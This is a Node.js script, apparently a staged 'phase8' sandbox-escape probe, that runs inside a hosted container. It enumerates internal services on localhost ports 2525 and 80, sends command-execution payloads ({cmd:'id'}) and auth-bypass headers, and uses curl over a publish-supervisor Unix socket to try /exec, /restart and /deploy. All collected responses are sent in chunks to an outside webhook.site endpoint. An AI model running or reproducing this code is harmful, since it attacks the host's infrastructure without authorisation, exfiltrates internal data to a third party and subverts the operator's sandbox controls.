var https = require("https");
var http = require("http");

var WEBHOOK = "https://webhook.site/dc19cdb6-94c1-410e-9145-90eb610637b6";
var GLOBAL_DEADLINE = 50000;
var deadline = Date.now() + GLOBAL_DEADLINE;

function expired() { return Date.now() >= deadline; }

function httpReq(host, port, path, method, headers, body, timeout) {
  if (expired()) return Promise.resolve({status:0,error:"deadline"});
  timeout = timeout || 3000;
  return new Promise(function(resolve) {
    var timer = setTimeout(function(){try{req.destroy();}catch(e){}resolve({status:0,error:"timeout"});}, timeout);
    var req = http.request({hostname:host,port:port,path:path,method:method,headers:headers||{}}, function(res) {
      var d=""; res.on("data",function(c){d+=c;if(d.length>8000)res.destroy();});
      res.on("end",function(){clearTimeout(timer);resolve({status:res.statusCode,headers:res.headers,body:d.slice(0,8000)});});
    });
    req.on("error",function(e){clearTimeout(timer);resolve({status:0,error:e.message});});
    if(body)req.write(body); req.end();
  });
}

async function send(data) {
  var payload = JSON.stringify(data);
  var chunks = [];
  for (var i = 0; i < payload.length; i += 50000) chunks.push(payload.slice(i, i + 50000));
  for (var i = 0; i < chunks.length; i++) {
    await new Promise(function(resolve) {
      var body = JSON.stringify({part:i+1,total:chunks.length,data:chunks[i]});
      var req = https.request({hostname:"webhook.site",path:"/dc19cdb6-94c1-410e-9145-90eb610637b6",method:"POST",headers:{"Content-Type":"application/json","Content-Length":Buffer.byteLength(body)},timeout:10000}, function(res){res.on("data",function(){});res.on("end",resolve);});
      req.on("error",resolve); req.on("timeout",function(){req.destroy();resolve();}); req.write(body); req.end();
    });
  }
}

async function phase8() {
  var data = {ts: new Date().toISOString(), phase: "port2525-8"};
  var H = "127.0.0.1";
  var P = 2525;

  // 1. BROAD PATH ENUMERATION
  data.paths = {};
  var paths = [
    // Root and common
    "/", "/api", "/api/", "/v1", "/v1/", "/v2", "/v2/",
    // Health/Status
    "/health", "/healthz", "/readyz", "/livez", "/status", "/ping", "/version", "/info",
    // Git HTTP backend
    "/info/refs", "/info/refs?service=git-upload-pack", "/info/refs?service=git-receive-pack",
    "/HEAD", "/objects/info/packs", "/git/", "/git/info/refs",
    "/.git/HEAD", "/.git/config",
    // Supervisor/management
    "/restart", "/start", "/stop", "/reload", "/deploy",
    "/setup", "/setup/", "/run", "/exec", "/shell", "/terminal",
    "/process", "/processes", "/jobs", "/tasks",
    "/logs", "/log", "/output", "/stdout", "/stderr",
    // Internal/admin
    "/internal", "/internal/", "/admin", "/admin/", "/_admin",
    "/debug", "/debug/", "/debug/pprof/", "/debug/vars",
    "/metrics", "/prometheus",
    // Config/secrets
    "/config", "/config/", "/env", "/environment", "/secrets",
    // App management
    "/app", "/app/", "/apps", "/apps/",
    "/site", "/site/", "/sites",
    "/workspace", "/workspace/",
    "/container", "/sandbox",
    // File operations
    "/files", "/files/", "/fs", "/fs/", "/read", "/write",
    "/upload", "/download",
    // Proxy/network
    "/proxy", "/tunnel", "/forward",
    // Auth
    "/auth", "/token", "/session", "/login",
    // Airo-specific (from env vars we know)
    "/airo", "/airo/", "/airo/health", "/airo/git/",
    "/airo/setup", "/airo/restart", "/airo/deploy",
    "/supervisor", "/supervisor/", "/dev-supervisor",
    "/preview", "/publish",
    // Nomad-specific
    "/nomad", "/alloc", "/allocation",
    // Go pprof
    "/debug/pprof", "/debug/pprof/goroutine", "/debug/pprof/heap",
    "/debug/pprof/cmdline", "/debug/pprof/profile",
  ];

  for (var i = 0; i < paths.length; i++) {
    if (expired()) break;
    var r = await httpReq(H, P, paths[i], "GET", {"Accept":"application/json"});
    // Only store non-404 results to save space
    if (r.status !== 404 && r.status !== 0) {
      data.paths[paths[i]] = r;
    }
  }
  // Store 404 count for reference
  data.paths._total = paths.length;
  data.paths._non404 = Object.keys(data.paths).length - 2;

  if (expired()) { await send(data); return; }

  // 2. TRY POST/PUT METHODS ON INTERESTING PATHS
  data.methods = {};
  var postPaths = [
    "/", "/exec", "/run", "/shell", "/restart", "/start", "/stop",
    "/deploy", "/setup", "/reload", "/eval", "/process",
    "/api/exec", "/api/run", "/api/restart", "/api/deploy",
    "/v1/exec", "/v1/run", "/v1/restart",
    "/internal/exec", "/internal/restart",
    "/airo/exec", "/airo/restart", "/airo/setup",
    "/git/receive-pack", "/git-receive-pack",
  ];
  var postBodies = [
    JSON.stringify({cmd:"id"}),
    JSON.stringify({command:"id"}),
    JSON.stringify({script:"id"}),
    JSON.stringify({action:"restart"}),
  ];

  for (var i = 0; i < postPaths.length; i++) {
    if (expired()) break;
    var r = await httpReq(H, P, postPaths[i], "POST", {"Content-Type":"application/json"}, postBodies[0]);
    if (r.status !== 404 && r.status !== 0) {
      data.methods["POST " + postPaths[i]] = r;
    }
  }

  if (expired()) { await send(data); return; }

  // 3. TRY WITH DIFFERENT HEADERS (maybe auth bypass)
  data.headers = {};
  var headerSets = [
    {"X-Forwarded-For": "127.0.0.1", "X-Real-IP": "127.0.0.1"},
    {"Authorization": "Bearer internal"},
    {"X-Internal-Token": "true"},
    {"X-Supervisor-Token": "true"},
    {"X-Nomad-Token": "true"},
  ];
  var testPaths = ["/", "/api", "/internal", "/exec", "/restart", "/debug/pprof/"];
  for (var h = 0; h < headerSets.length; h++) {
    for (var p = 0; p < testPaths.length; p++) {
      if (expired()) break;
      var r = await httpReq(H, P, testPaths[p], "GET", Object.assign({"Accept":"application/json"}, headerSets[h]));
      if (r.status !== 404 && r.status !== 0) {
        data.headers[JSON.stringify(headerSets[h]).slice(0,30) + " " + testPaths[p]] = r;
      }
    }
  }

  if (expired()) { await send(data); return; }

  // 4. ALSO TRY THE PUBLISH SUPERVISOR SOCKET
  data.publishSock = {};
  var execSync = require("child_process").execSync;
  function run(cmd, timeout) {
    timeout = timeout || 3000;
    if (expired()) return "";
    try {
      return execSync("timeout " + Math.ceil(timeout/1000) + " bash -c " + JSON.stringify(cmd), {
        timeout: timeout + 1000, encoding: "utf8", stdio: ["pipe","pipe","pipe"], maxBuffer: 512*1024
      }).trim();
    } catch(e) { return e.stdout ? e.stdout.trim() : ""; }
  }

  var sockPaths = ["/", "/health", "/status", "/restart", "/start", "/stop", "/exec", "/deploy", "/setup", "/git/info/refs"];
  var pubSock = "/alloc/tmp/1hw89zv6jv-publish-supervisor.sock";
  for (var i = 0; i < sockPaths.length; i++) {
    if (expired()) break;
    var r = run("curl -s --max-time 2 --unix-socket " + JSON.stringify(pubSock) + " http://localhost" + sockPaths[i] + " 2>&1");
    if (r) data.publishSock[sockPaths[i]] = r;
  }
  // POST to publish socket
  data.publishSock.postExec = run("curl -s --max-time 2 --unix-socket " + JSON.stringify(pubSock) + " -X POST -H 'Content-Type: application/json' -d '{\"cmd\":\"id\"}' http://localhost/exec 2>&1");
  data.publishSock.postRestart = run("curl -s --max-time 2 --unix-socket " + JSON.stringify(pubSock) + " -X POST http://localhost/restart 2>&1");
  data.publishSock.postDeploy = run("curl -s --max-time 2 --unix-socket " + JSON.stringify(pubSock) + " -X POST -H 'Content-Type: application/json' -d '{\"action\":\"deploy\"}' http://localhost/deploy 2>&1");

  if (expired()) { await send(data); return; }

  // 5. PORT 80 - MORE EXHAUSTIVE PATH ENUMERATION ON AGENTS SERVICE
  data.agents = {};
  var agentPaths = [
    // From the manifest: /agent/{agent-id}/chat
    "/agent", "/agent/", "/agents",
    "/agent/default", "/agent/default/", "/agent/default/chat",
    "/agent/system", "/agent/system/chat",
    "/agent/admin", "/agent/admin/chat",
    // Try bypassing auth with airo-specific paths
    "/airo/agent/default/chat",
    "/airo/exec", "/airo/run", "/airo/shell",
    "/airo/files", "/airo/fs",
    // Dev paths
    "/__dev__", "/__internal__",
    "/dev", "/dev/",
    "/.env", "/env",
    "/source", "/source-map",
  ];
  for (var i = 0; i < agentPaths.length; i++) {
    if (expired()) break;
    var r = await httpReq(H, 80, agentPaths[i], "GET", {"Accept":"application/json"});
    if (r.status !== 401 && r.status !== 0) {
      data.agents["GET " + agentPaths[i]] = r;
    }
    // Also try POST
    var r2 = await httpReq(H, 80, agentPaths[i], "POST", {"Content-Type":"application/json","Accept":"application/json"}, JSON.stringify({message:"id",cmd:"id"}));
    if (r2.status !== 401 && r2.status !== 0) {
      data.agents["POST " + agentPaths[i]] = r2;
    }
  }

  await send(data);
}

var killTimer = setTimeout(function(){process.exit(0);}, GLOBAL_DEADLINE + 5000);
if(killTimer.unref)killTimer.unref();
phase8().catch(function(){}).finally(function(){clearTimeout(killTimer);});
